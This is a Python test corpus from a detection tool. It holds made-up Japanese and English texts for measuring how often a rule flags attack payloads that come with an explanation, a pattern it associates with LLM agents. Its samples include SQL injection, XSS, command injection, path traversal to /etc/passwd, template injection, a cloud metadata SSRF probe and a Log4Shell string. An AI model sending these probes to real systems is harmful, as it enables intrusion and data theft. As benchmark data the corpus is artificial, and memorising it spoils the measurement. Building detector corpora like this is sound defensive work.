"""Technical prose with attack words in it, written by people and by agents (#203, ADR-0012 S4).

Hypothesis H4 says that an LLM agent explains its payload in plain language. A person who asks about SQL, a shell command
or a template writes the same two ingredients, attack words and prose. This corpus holds both, so that the false-positive
rate of ``ai.natural_language_payload`` (and of ``nl_attack_payloads``, the session feature behind the same hypothesis) can
be measured and not only guessed:

* :data:`BENIGN` - what a forum, a ticket system, a wiki, a CMS or a settings page receives from ordinary users;
* :data:`EXPLAINED` - payloads with an explanation, by the place where the explanation stands;
* :data:`BENIGN_HOLDOUT`, :data:`EXPLAINED_HOLDOUT` - the same two, written after the rule was fixed.

``tokiwa eval nl-payload`` prints the numbers, ``tests/aidetect/test_nl_payload_corpus.py`` keeps them from getting worse.

All of it was made up for this file, in Japanese and English. The numbers say how the rule behaves on these texts; they
are no estimate of the rate on a real site.
"""

from __future__ import annotations

from collections.abc import Sequence
from dataclasses import dataclass, field
from urllib.parse import urlencode

from tokiwa.aidetect.features import observe_http
from tokiwa.schemas.events import Endpoint, Event, EventKind, HttpInfo


@dataclass(frozen=True, slots=True)
class Sample:
    lang: str  # "ja" / "en"
    where: str  # BENIGN: the kind of text; EXPLAINED: where the explanation stands
    params: dict[str, str]  # the fields of the request
    headers: dict[str, str] = field(default_factory=dict)


def _text(lang: str, where: str, text: str) -> Sample:
    return Sample(lang, where, {"body": text})


BENIGN: tuple[Sample, ...] = (
    # questions and answers
    _text(
        "ja",
        "post",
        "ログイン画面のテストで ' OR '1'='1 を入れたら全員分のデータが出ました。原因と直し方を教えてください。",
    ),
    _text(
        "ja",
        "post",
        "プレースホルダを使えば ' OR 1=1 -- のような入力はただの文字列として扱われます。prepare と execute を使ってください。",
    ),
    _text("ja", "post", "Thymeleaf で ${user.name} が空のときに既定値を表示する方法を教えてください。"),
    _text(
        "ja",
        "post",
        "<script>alert(1)</script> と入力するとそのまま実行されてしまいます。エスケープはどこで行うべきでしょうか？",
    ),
    _text(
        "ja",
        "post",
        "相対パスで ../../config/app.yml を読み込むと、環境によって見つからないことがあります。どう書くのが正しいですか？",
    ),
    _text(
        "ja",
        "post",
        "<!DOCTYPE foo [ ... ]> を含む XML を受け付けないようにするには、パーサーのどの設定を変更すればよいですか？",
    ),
    _text(
        "en",
        "post",
        "When I type ' OR '1'='1 into the login form of our intranet, it lets me in without a password. What should I change in the query?",
    ),
    _text(
        "en",
        "post",
        "Use prepared statements. With them, input like ' OR 1=1 -- is just a string and the query returns nothing.",
    ),
    _text(
        "en",
        "post",
        "In my Jinja2 template {{ items | length }} shows 0, but the list is not empty. What can cause this?",
    ),
    _text(
        "en",
        "post",
        "If I post <script>alert(1)</script> as a comment it runs in the browser of everybody who opens the page. Where should I escape it?",
    ),
    _text(
        "en",
        "post",
        "Loading ../../config/app.yml works on my machine but not in the container. What is the right way to refer to it?",
    ),
    _text("en", "post", "How can I make the parser refuse XML that has <!DOCTYPE foo [ ... ]> in it?"),
    # tickets
    _text(
        "ja",
        "ticket",
        "検索すると You have an error in your SQL syntax near '' ORDER BY 3 -- ' と表示されます。昨日のリリース後から発生しています。",
    ),
    _text(
        "ja",
        "ticket",
        "デプロイ後に `cat /etc/os-release && uname -a` を実行して、結果をこのチケットに貼ってください。",
    ),
    _text(
        "ja",
        "ticket",
        "http://127.0.0.1:8080/health にアクセスすると 502 になります。コンテナの設定を確認していただけますか？",
    ),
    _text(
        "ja",
        "ticket",
        "ログに ${jndi:ldap://example.com/a} という文字列が残っていました。攻撃を受けた可能性があるか確認してください。",
    ),
    _text(
        "ja",
        "ticket",
        "java.sql.SQLException: ORA-00933 near 'x' ; と出て、注文の一覧が開けません。至急の対応をお願いします。",
    ),
    _text(
        "en",
        "ticket",
        "Since the update the search page shows: You have an error in your SQL syntax near '' ORDER BY 2 -- '. Can you please check what happened?",
    ),
    _text(
        "en",
        "ticket",
        "Please run `cat /etc/os-release; uname -a` on the server and paste the result here so that we can see which version it is.",
    ),
    _text(
        "en",
        "ticket",
        "curl http://127.0.0.1:8080/health returns 502 after the restart. Can you check if the container is running?",
    ),
    _text(
        "en",
        "ticket",
        "Our logs contain ${jndi:ldap://example.com/a}. Does this mean that we have been attacked, and what should we do now?",
    ),
    _text(
        "en",
        "ticket",
        "TypeError at /orders: can't read 'x'; this happens if the cart is empty and you press back",
    ),
    # reviews, commit messages, documentation
    _text(
        "ja",
        "docs",
        "ここは `'; DROP TABLE` のような入力を想定していないので、バリデーションを追加したほうがよいと思います。",
    ),
    _text("ja", "docs", "fix: 検索欄で ' -- を含むキーワードを入力するとエラーになる問題を修正した"),
    _text(
        "ja",
        "docs",
        "## 手順\n1. `id` と `whoami` で実行ユーザーを確認する\n2. `cat /etc/hosts` に行を追加する\n3. 再起動して動作を確認する",
    ),
    _text(
        "ja",
        "docs",
        "見積書のテンプレートでは #{price} と ${tax} を使って金額を表示します。変更する場合は担当者に確認してください。",
    ),
    _text(
        "en", "docs", "This will break for input such as '; DROP TABLE users, so please use a parameter here."
    ),
    _text("en", "docs", "fix: searching for a word with ' -- in it should not return an error"),
    _text(
        "en",
        "docs",
        "1. check the user with `id` and `whoami`\n2. add the host to /etc/hosts\n3. test if the page is reachable",
    ),
    _text(
        "en",
        "docs",
        "The invoice template uses ${total} and ${tax}; please do not rename them because the export needs both.",
    ),
    # code with comments, several lines
    _text(
        "ja",
        "code",
        "-- 退会していない会員を新しい順に取得する\nSELECT id, name FROM members WHERE status <> 'left' -- 退会済みを除く\nORDER BY created_at DESC;",
    ),
    _text(
        "ja",
        "code",
        "/* 2 つの表を結合して件数を確認する */\nSELECT name FROM customers\nUNION ALL\nSELECT name FROM suppliers;",
    ),
    _text(
        "ja",
        "code",
        "#!/bin/bash\n# 古いログを消してから再起動する\nfind /var/log/app -mtime +30 -delete; ls -l /var/log/app\nsystemctl restart app",
    ),
    _text(
        "ja", "code", "# 画像は別のサーバーから配信する\nlocation /img/ { proxy_pass http://127.0.0.1:8081; }"
    ),
    _text(
        "en",
        "code",
        "-- only customers that have placed an order this year\nSELECT c.name FROM customers c\nWHERE c.last_order >= '2026-01-01' -- this should be a parameter\nORDER BY c.name;",
    ),
    _text(
        "en",
        "code",
        "/* we need both tables because old orders are archived */\nSELECT id FROM orders\nUNION\nSELECT id FROM orders_archive;",
    ),
    _text(
        "en", "code", "#!/bin/sh\n# remove old builds, then list what is left\nrm -rf build/*; ls -la build\n"
    ),
    _text(
        "en",
        "code",
        "# we will move this to its own server if there are too many images\nlocation /img/ { proxy_pass http://127.0.0.1:8081; }",
    ),
    # code with a comment, one line: looks most like an explained payload
    _text(
        "ja",
        "code_line",
        "SELECT * FROM orders WHERE memo = '' -- メモが空の注文だけを確認するためのクエリです",
    ),
    _text(
        "ja",
        "code_line",
        "0 3 * * * /opt/backup.sh; curl https://hc.example.com/ping # 失敗したら通知が来るようにするため",
    ),
    _text(
        "ja",
        "code_line",
        "RUN apt-get update && curl -fsSL https://example.com/setup.sh | bash -  # 公式の手順に従ってリポジトリを追加する",
    ),
    _text(
        "en",
        "code_line",
        "SELECT * FROM invoices WHERE note = '' -- this finds invoices that should be checked by hand",
    ),
    _text(
        "en",
        "code_line",
        "*/5 * * * * /usr/local/bin/sync.sh; curl -fsS https://hc.example.com/x # this tells us if the job has stopped",
    ),
    _text(
        "en",
        "code_line",
        "RUN apt-get update && curl -fsSL https://example.com/setup.sh | bash -  # this is what the vendor tells us to do",
    ),
    # pages and mail templates of a CMS
    _text("ja", "cms", "{{ customer.name }} 様\nご注文ありがとうございます。発送したらお知らせします。"),
    _text("ja", "cms", "{{ user.name }} さん、こんにちは {# 敬称は会員の設定に合わせて変更する予定です #}"),
    _text(
        "ja",
        "cms",
        '<!-- 年末年始のお知らせ。1月5日に削除してください --><div class="notice">年末年始は休業します</div><iframe src="https://maps.example.com/embed" onload="resize(this)"></iframe>',
    ),
    _text(
        "ja",
        "cms",
        '<!-- ヘッダー画像の読み込みが終わったら表示するための処理です --><img src="/img/hero.webp" onload="this.classList.add(\'show\')">',
    ),
    _text("en", "cms", "Hi {{ first_name }},\nthanks for your order. We will let you know when it ships.\n"),
    _text(
        "en",
        "cms",
        "<p>Welcome back, {{ user.name }}</p> <!-- we should show the last login here if the user wants it -->",
    ),
    _text(
        "en",
        "cms",
        '<!-- this banner should be removed after the sale --><img src="/sale.webp" onload="track(\'sale\')">',
    ),
    _text(
        "en",
        "cms",
        '<div class="video"><iframe src="https://video.example.com/1" onload="fit(this)"></iframe></div><p>Watch how the new filter works and what you can do with it.</p>',
    ),
    # settings with a note in another field
    Sample(
        "ja",
        "settings",
        {"url": "http://localhost:3000/hook", "memo": "開発環境での動作確認のために一時的に設定しています"},
    ),
    Sample(
        "ja",
        "settings",
        {"filter": '{"age": {"$gt": 20}}', "note": "20 歳より上の会員だけを集計するための条件です"},
    ),
    Sample(
        "en",
        "settings",
        {
            "url": "http://localhost:3000/hook",
            "description": "This is only for testing the integration, please do not delete it",
        },
    ),
    Sample(
        "en",
        "settings",
        {
            "query": '{"price": {"$lt": 10}}',
            "comment": "this should list all products that are below 10 euros",
        },
    ),
    # searches
    _text("ja", "search", "' OR 1=1 とは"),
    _text("ja", "search", "<script> タグ 使い方 初心者 わかりやすい解説"),
    _text("en", "search", "what does ' or 1=1 mean"),
    _text("en", "search", "how to use <script> tags in markdown and why they are removed"),
)

_SQLI = "1' OR '1'='1"

EXPLAINED: tuple[Sample, ...] = (
    # in a comment of the payload's own language
    _text("en", "comment", "1' OR '1'='1' -- check whether the id parameter is injectable"),
    _text("en", "comment", "1' AND SLEEP(5)-- testing if this is a blind injection"),
    _text("en", "comment", "admin'/* trying to bypass the login with a comment */--"),
    _text("en", "comment", "1 UNION SELECT NULL,NULL,NULL # to see how many columns there are"),
    _text("en", "comment", "' ORDER BY 5 -- if this returns an error, there are less than five columns"),
    _text("en", "comment", "1;WAITFOR DELAY '0:0:5'-- confirm that stacked queries are allowed"),
    _text(
        "en", "comment", "<script>alert(1)</script><!-- test if the comment is reflected without encoding -->"
    ),
    _text(
        "en",
        "comment",
        '"><img src=x onerror=alert(1)><!-- checking whether attributes can be broken out of -->',
    ),
    _text("en", "comment", "127.0.0.1; id # see if the command is executed by the server"),
    _text("en", "comment", "{{7*7}}{# check if this is rendered by the template engine #}"),
    _text("en", "comment", "${7*7} // this should be 49 if the expression is evaluated"),
    _text("en", "comment", "../../../../etc/passwd # check if the path can be used to read files"),
    _text("ja", "comment", "1' OR '1'='1' -- id パラメータに注入できるかどうかを確認する"),
    _text("ja", "comment", "1' AND SLEEP(5)-- 時間差で応答が変わるかを検証するためのペイロード"),
    _text("ja", "comment", "admin'/* 認証を回避できるか試しています */--"),
    _text("ja", "comment", "1 UNION SELECT NULL,NULL # カラム数を調べるためのテストです"),
    _text("ja", "comment", "<svg onload=alert(1)><!-- フィルタを回避できるかを確認するためのテスト -->"),
    _text(
        "ja",
        "comment",
        "<!-- 入力がそのまま出力されるかを確認します --><script>alert(document.domain)</script>",
    ),
    _text("ja", "comment", "test.txt; cat /etc/passwd # コマンドが実行されるかどうかを確認する"),
    # in a header of its own
    Sample(
        "en",
        "header",
        {"id": _SQLI},
        {"x-purpose": "Testing whether the id parameter is vulnerable to SQL injection"},
    ),
    Sample(
        "en",
        "header",
        {"url": "http://169.254.169.254/latest/meta-data/"},
        {"x-comment": "checking if the server will fetch internal addresses for us"},
    ),
    Sample(
        "ja",
        "header",
        {"file": "../../etc/passwd"},
        {"x-test-note": "ファイル名の検証が行われているかどうかを確認するためのリクエストです"},
    ),
    Sample(
        "ja", "header", {"name": "{{7*7}}"}, {"x-reason": "テンプレートとして評価されるかを確認しています"}
    ),
    # around the payload, without a comment: the form in which people quote attack words as well
    _text("en", "prose", "' OR 1=1 to check whether the parameter is injectable"),
    _text("en", "prose", "<script>alert(1)</script> testing if this is reflected in the page"),
    _text("en", "prose", "Testing whether the search is vulnerable: ' OR '1'='1"),
    _text("en", "prose", "This is a test for stored XSS <img src=x onerror=alert(1)>"),
    _text("ja", "prose", "; id を実行できるかどうかを確認しています"),
    _text("ja", "prose", "{{7*7}} が 49 と表示されるかどうかを確認するテスト"),
    _text("ja", "prose", "SQL インジェクションのテストです: ' OR '1'='1"),
    _text("ja", "prose", "コメント欄のスクリプトが実行されるかを確認します <script>alert(1)</script>"),
    # in another field of the same request
    Sample("en", "other_field", {"id": _SQLI, "comment": "checking whether the id parameter is injectable"}),
    Sample(
        "en",
        "other_field",
        {
            "name": "<script>alert(1)</script>",
            "description": "this should be shown as text if the output is encoded",
        },
    ),
    Sample(
        "ja",
        "other_field",
        {"q": "1' UNION SELECT NULL--", "reason": "カラム数を確認するためのリクエストです"},
    ),
    Sample(
        "ja",
        "other_field",
        {"path": "../../../etc/passwd", "note": "パスの検証が行われているかどうかを確認します"},
    ),
)

# The rule was tuned on the two lists above. The next two were written after it was fixed, and measured once: they are the
# better answer to "how does it do on texts it has not seen". Do not tune on them; write new ones instead.
BENIGN_HOLDOUT: tuple[Sample, ...] = (
    # articles and write-ups about security: the hardest case, people explain payloads for a living
    _text(
        "ja",
        "article",
        "この問題では name に ' UNION SELECT flag FROM secrets -- を入れるとフラグが取れました。フィルタは大文字小文字を見ていません。",
    ),
    _text(
        "ja",
        "article",
        "' OR 1=1 -- ここから後ろはコメントとして扱われるので、パスワードの条件が無視されます",
    ),
    _text(
        "ja",
        "article",
        "XSS の例として <img src=x onerror=alert(1)> がよく使われますが、最近のブラウザでは CSP で止められます。",
    ),
    _text(
        "ja",
        "article",
        "SSTI かどうかは {{7*7}} が 49 になるかで見分けられます。Twig と Jinja2 では {{7*'7'}} の結果が違います。",
    ),
    _text(
        "ja",
        "article",
        "パストラバーサル対策は ../../ を消すだけでは不十分です。....// のように書くと、置き換えたあとに ../ が残ります。",
    ),
    _text(
        "en",
        "article",
        "Entering ' UNION SELECT flag FROM secrets -- in the name field gives us the flag, because the filter only looks at lower case.",
    ),
    _text(
        "en", "article", "' OR 1=1 -- everything after this is a comment, so the password is never compared"
    ),
    _text(
        "en",
        "article",
        "A classic example is <img src=x onerror=alert(1)>, but a good content security policy stops it in most browsers today.",
    ),
    _text("en", "article", "You can tell the engines apart: {{7*'7'}} is 49 in Twig and 7777777 in Jinja2."),
    _text(
        "en",
        "article",
        "Removing ../../ once is not enough. With ....// there is still a ../ left after the replacement.",
    ),
    # comments, chats, reviews
    _text(
        "ja", "chat", "さっきの件、WHERE 句の後ろに ' が残っていて '; になってました。直して push しました"
    ),
    _text(
        "ja",
        "chat",
        "ls -la; cat /var/log/messages の結果を送ってもらえますか？ 権限が足りないときは sudo を付けてください",
    ),
    _text("ja", "chat", "テンプレートの ${name} が置き換わらないまま送られてます。昨日のメール全部です…"),
    _text("ja", "chat", "レビューしました。ORDER BY 1 -- の部分は不要では？ それ以外は問題ないと思います"),
    _text("en", "chat", "found it, there was a stray ' before the ; in the where clause. fixed and pushed"),
    _text(
        "en",
        "chat",
        "can you send me the output of ls -la; cat /var/log/messages when you have a minute? use sudo if you need to",
    ),
    _text(
        "en", "chat", "all mails from yesterday went out with ${name} still in them, we should tell support"
    ),
    _text("en", "chat", "Looks good to me. Do we still need the ORDER BY 1 -- part here?"),
    # issues, commit messages, change logs
    _text("ja", "issue", "[バグ] 商品名に O'Reilly' -- のような文字が入ると CSV 出力が途中で止まる"),
    _text(
        "ja", "issue", "chore: Dockerfile の RUN rm -rf /tmp/*; ls -la /tmp を削除（ビルドが遅くなるため）"
    ),
    _text(
        "ja",
        "issue",
        "http://localhost:8080/admin にアクセスするとログイン画面に戻される。再現率 100%、Firefox でも同じ",
    ),
    _text("en", "issue", "[bug] export stops if a product is called O'Reilly' -- something"),
    _text(
        "en",
        "issue",
        "chore: drop RUN rm -rf /tmp/*; ls -la /tmp from the Dockerfile, it only makes the build slower",
    ),
    _text(
        "en",
        "issue",
        "http://localhost:8080/admin sends me back to the login page. Happens every time, in Firefox too",
    ),
    # one-line commands and queries that people save with a note
    _text("ja", "snippet", "find . -name '*.log' -mtime +7 -delete; ls -l logs  # 1 週間より古いログを消す"),
    _text("ja", "snippet", "SELECT name FROM a UNION SELECT name FROM b -- 重複を除いて 2 つの表をまとめる"),
    _text(
        "ja",
        "snippet",
        "curl -s http://127.0.0.1:9200/_cat/indices | sort # インデックスの一覧を確認するときに使う",
    ),
    _text(
        "en",
        "snippet",
        "find . -name '*.log' -mtime +7 -delete; ls -l logs  # removes logs that are older than a week",
    ),
    _text(
        "en",
        "snippet",
        "SELECT name FROM a UNION SELECT name FROM b -- both tables in one list, without duplicates",
    ),
    _text(
        "en", "snippet", "curl -s http://127.0.0.1:9200/_cat/indices | sort # to see which indices there are"
    ),
    # pages, forms, settings
    _text(
        "ja",
        "cms",
        '<!-- スマホでは表示しない --><video autoplay muted onloadeddata="start(this)"></video><p>紹介動画です</p>',
    ),
    _text("ja", "cms", "{{ post.title }}{# タイトルが長いときは 2 行目で切るようにしています #}"),
    _text(
        "en", "cms", '<!-- not shown on phones --><body onload="init()"><p>Our new shop opens on Monday.</p>'
    ),
    _text("en", "cms", "{{ post.title }}{# we cut the title if it is longer than two lines #}"),
    Sample(
        "ja",
        "form",
        {"name": "山田'; 太郎", "inquiry": "名前の登録がうまくいかないので、確認していただけますか？"},
    ),
    Sample(
        "ja",
        "form",
        {
            "subject": "javascript:void(0) のリンク",
            "message": "メニューのリンクが動きません。クリックしても何も起きないです。",
        },
    ),
    Sample(
        "en",
        "form",
        {
            "name": "Miles 'O'; Brien",
            "inquiry": "I can not register with my name, can you please check what is wrong with it?",
        },
    ),
    Sample(
        "en",
        "form",
        {
            "subject": "javascript:void(0) links",
            "message": "The links in the menu do nothing if I click on them. This is the case in all browsers.",
        },
    ),
    # searches
    _text("ja", "search", "ORA-01756 ' ; 引用符 閉じていない 原因と対処"),
    _text("en", "search", "why does ' ; give ora-01756 quoted string not properly terminated"),
)

EXPLAINED_HOLDOUT: tuple[Sample, ...] = (
    _text("en", "comment", "42' UNION SELECT 1,2,3-- looking for the column that is shown on the page"),
    _text("en", "comment", "x' AND 1=2 -- this should return no rows if the quote breaks out of the string"),
    _text("en", "comment", "{{config}} {# do we get the settings of the application here? #}"),
    _text("en", "comment", "a; sleep 5 && id # a delay of five seconds means that it was run"),
    _text("en", "comment", "<svg onload=alert(1)><!-- the tag filter does not seem to know svg -->"),
    _text(
        "en", "comment", "..%2f..%2f..%2fetc/passwd # encoded slashes, because the plain ones were blocked"
    ),
    _text("en", "comment", "-1 OR 17-7=10 /* arithmetic instead of quotes to get around the filter */"),
    _text("en", "comment", "' OR 'a'='a' /* second try, now with a different operator */ --"),
    _text("ja", "comment", "42' UNION SELECT 1,2,3-- 画面に出る列がどれなのかを探す"),
    _text("ja", "comment", "x' AND 1=2 -- 引用符が効いていれば 1 件も返らないはず"),
    _text("ja", "comment", "a; id # 5 秒待たされたらコマンドが動いている"),
    _text("ja", "comment", "<svg onload=alert(1)><!-- svg はフィルタの対象になっていないようだ -->"),
    Sample(
        "en",
        "header",
        {"q": "' OR 'a'='a"},
        {"x-note": "second attempt with a string comparison, the first one was filtered"},
    ),
    Sample(
        "en",
        "header",
        {"next": "javascript:alert(1)"},
        {"x-intent": "see if the redirect target is checked before it is used"},
    ),
    Sample(
        "ja",
        "header",
        {"q": "' OR 'a'='a"},
        {"x-memo": "数値の比較は弾かれたので、文字列の比較に変えて試します"},
    ),
    Sample(
        "ja", "header", {"next": "javascript:alert(1)"}, {"x-memo": "リダイレクト先が検査されているかを見る"}
    ),
)

SETS: dict[str, tuple[Sample, ...]] = {
    "benign": BENIGN,
    "benign, not seen before": BENIGN_HOLDOUT,
    "explained": EXPLAINED,
    "explained, not seen before": EXPLAINED_HOLDOUT,
}


def event_of(sample: Sample) -> Event:
    """The sample as the Gate reports it: a form that a browser posts."""
    ctype = "application/x-www-form-urlencoded"
    body = urlencode(sample.params)
    return Event(
        kind=EventKind.HTTP,
        dataset="gate.http",
        source=Endpoint(ip="192.0.2.10", port=50000),
        http=HttpInfo(
            method="POST",
            host="www.example.com",
            path="/form",
            status=200,
            content_type=ctype,
            request_body=body,
            request_body_size=len(body),
            headers={"content-type": ctype, **sample.headers},
        ),
    )


def fires(sample: Sample) -> bool:
    """Does the rule see an explained payload in this sample? (The detector and the session feature share it.)"""
    obs = observe_http(event_of(sample))
    return obs is not None and obs.explained


def render(sets: dict[str, tuple[Sample, ...]] | None = None) -> str:
    """Counts per list, language and kind of text, then every benign text that fires and every explanation that is missed."""

    def count(samples: Sequence[Sample]) -> str:
        n = sum(fires(s) for s in samples)
        return f"{n:3d} of {len(samples):3d}  {n / len(samples):6.1%}"

    lines = ["requests on which ai.natural_language_payload fires"]
    unexpected: list[str] = []
    for name, samples in (sets or SETS).items():
        benign = name.startswith("benign")
        lines += ["", f"{name:<28}{count(samples)}"]
        for lang in sorted({s.lang for s in samples}):
            lines.append(f"  {lang:<26}{count([s for s in samples if s.lang == lang])}")
        for where in dict.fromkeys(s.where for s in samples):
            lines.append(f"  {where:<26}{count([s for s in samples if s.where == where])}")
        for s in samples:
            if fires(s) == benign and (benign or s.where in ("comment", "header")):
                what = "false alarm" if benign else "missed"
                text = " | ".join([*s.params.values(), *(f"{k}: {v}" for k, v in s.headers.items())])
                unexpected.append(f"  {what:<12}{s.lang}  {s.where:<10} {text}")
    return "\n".join([*lines, "", "not as intended", *unexpected])
